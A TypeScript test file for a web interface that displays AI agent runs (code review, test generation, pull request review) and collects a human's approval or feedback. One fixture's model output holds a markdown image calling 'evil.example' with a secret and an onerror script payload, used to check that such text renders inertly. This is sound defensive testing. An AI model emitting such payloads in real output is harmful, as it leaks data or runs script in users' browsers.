import { cleanup, fireEvent, render, screen } from "@testing-library/react";
import userEvent from "@testing-library/user-event";
import { afterEach, beforeEach, expect, test, vi } from "vitest";
import type { Run } from "./api";
import { App } from "./App";

const running: Run = {
  run_id: "r1", status: "running", plan: [], plan_reason: "", agents_run: [], results: [],
  tests: null, pr_review: null, approval: null, error: null,
};
const waiting: Run = {
  ...running, status: "waiting_for_approval", plan: ["review", "test_gen"], agents_run: ["review"],
  results: ["review: ## Real bug\n![x](https://evil.example/?q=secret) <img src=x onerror=alert(1)>"],
  tests: {
    status: "test_failure", code: "class ATest {}", output: "1 tests failed", attempts: 1,
    coverage: { lines: 4, lines_covered: 3, branches: 2, branches_covered: 1, never_ran: [7], half_tested: [] },
    first_coverage: null,
    set_aside: ["@Test void guess() {}"],
  },
  approval: { question: "Keep these tests?" },
};

// The fake server gives these answers in order, and keeps every request for the test to look at.
let answers: (Run | { status: number; detail: string } | "offline")[];
let requests: { method: string; path: string; key: string; body: any }[];

beforeEach(() => {
  answers = [];
  requests = [];
  localStorage.clear();
  sessionStorage.clear();
  location.hash = "";
  // Don't wait two real seconds between questions.
  const realTimeout = setTimeout;
  vi.stubGlobal("setTimeout", (action: () => void, ms?: number) => realTimeout(action, ms === 2000 ? 5 : ms));
  vi.stubGlobal("fetch", async (path: string, options: any) => {
    requests.push({
      method: options.method, path, key: options.headers["X-API-Key"], body: options.body && JSON.parse(options.body),
    });
    const answer = answers.shift();
    if (!answer) throw new Error(`Nobody expected ${options.method} ${path}`);
    if (answer === "offline") throw new TypeError("Failed to fetch");
    if ("detail" in answer) return new Response(JSON.stringify(answer), { status: answer.status });
    return new Response(JSON.stringify(answer), { status: options.method === "GET" ? 200 : 202 });
  });
});

afterEach(() => {
  cleanup();
  vi.unstubAllGlobals();
});

function openRunPage() {
  location.hash = "#/run/r1";
  render(<App />);
}

test("starts a run, asks until it stops, then stops asking", async () => {
  answers = [running, running, { ...running, plan: ["review", "test_gen"] }, waiting];
  render(<App />);
  await userEvent.click(screen.getByText("Fill in an example with a bug"));
  await userEvent.click(screen.getByRole("button", { name: "Start" }));

  await screen.findByRole("heading", { name: "Waiting for you" });
  expect(requests[0]).toMatchObject({ method: "POST", path: "/runs" });
  expect(requests[0].body.code).toContain("class Discount");
  await new Promise((done) => setTimeout(done, 50));
  expect(requests).toHaveLength(4);
});

test("a rejection needs feedback, and the run goes on", async () => {
  answers = [waiting, running, { ...waiting, status: "finished", approval: null, agents_run: ["review", "test_gen"] }];
  openRunPage();
  const send = await screen.findByRole("button", { name: "Send answer" });
  expect(send).toHaveProperty("disabled", true); // nothing is chosen for the human
  await userEvent.click(screen.getByLabelText("Write them again"));
  await userEvent.click(send);
  expect(requests).toHaveLength(1); // the browser refuses to send the empty field
  await userEvent.type(screen.getByLabelText(/What should change/), "Test 100 too");
  await userEvent.click(send);
  await screen.findByRole("heading", { name: "Finished" });
  expect(requests[1]).toMatchObject({ path: "/runs/r1/decision", body: { approved: false, feedback: "Test 100 too" } });
});

test("text from the model can't load anything", async () => {
  answers = [waiting];
  openRunPage();
  await screen.findByRole("heading", { name: "Real bug" });
  expect(document.querySelector("main img, main a")).toBeNull();
});

test("shows failed extra tests, and coverage only when the server measured it", async () => {
  answers = [waiting];
  openRunPage();
  await screen.findByText(/3 of 4 lines and 1 of 2 outcomes/);
  screen.getByText("Lines that never ran: 7");
  screen.getByText("@Test void guess() {}");
  cleanup();

  answers = [{ ...waiting, tests: { ...waiting.tests!, coverage: null } }];
  openRunPage();
  await screen.findByText("class ATest {}");
  expect(screen.queryByText("Coverage")).toBeNull();
});

test("sending the key starts one run, not two", async () => {
  answers = [{ status: 401, detail: "Send your key" }, running, waiting];
  render(<App />);
  await userEvent.click(screen.getByText("Fill in an example with a bug"));
  await userEvent.click(screen.getByRole("button", { name: "Start" }));
  await userEvent.type(await screen.findByLabelText(/needs its API key/), "k1");
  await userEvent.click(screen.getByRole("button", { name: "Use this key" }));
  await screen.findByRole("heading", { name: "Waiting for you" });
  expect(requests.filter((request) => request.method === "POST")).toHaveLength(2); // the refused one and the real one
});

test("asks for the key when the server wants one", async () => {
  answers = [{ status: 401, detail: "Send your key" }, waiting];
  openRunPage();
  fireEvent.change(await screen.findByLabelText(/needs its API key/), { target: { value: "k1" } });
  await userEvent.click(screen.getByRole("button", { name: "Use this key" }));
  await screen.findByRole("heading", { name: "Waiting for you" });
  expect(requests.map((request) => request.key)).toEqual(["", "k1"]);
});

test("keeps asking when the connection drops, but not when the run doesn't exist", async () => {
  answers = [running, "offline", waiting];
  openRunPage();
  await screen.findByRole("heading", { name: "Waiting for you" });
  cleanup();

  requests = [];
  answers = [{ status: 404, detail: "No run with this id" }];
  openRunPage();
  await screen.findByText("No run with this id");
  await new Promise((done) => setTimeout(done, 50));
  expect(requests).toHaveLength(1);
});

test("shows a pull request review and where it was posted", async () => {
  const finding = { path: "A.java", line: 7, severity: "bug" as const, problem: "Wrong sign", fix: "Use >=" };
  answers = [{
    ...running, status: "finished", plan: ["pr_review"], agents_run: ["pr_review"],
    results: ["pr_review: as text", "pr_review: posted at https://github.com/o/r/pull/1#r1"],
    pr_review: { summary: "1 bugs", warnings: ["Read line 3 yourself."], skipped: [], comments: [], elsewhere: [finding] },
  }];
  openRunPage();
  await screen.findByText("Wrong sign");
  screen.getByText("Read line 3 yourself.");
  const link = screen.getByRole("link", { name: /Open the posted review/ });
  expect(link.getAttribute("href")).toBe("https://github.com/o/r/pull/1#r1");
});
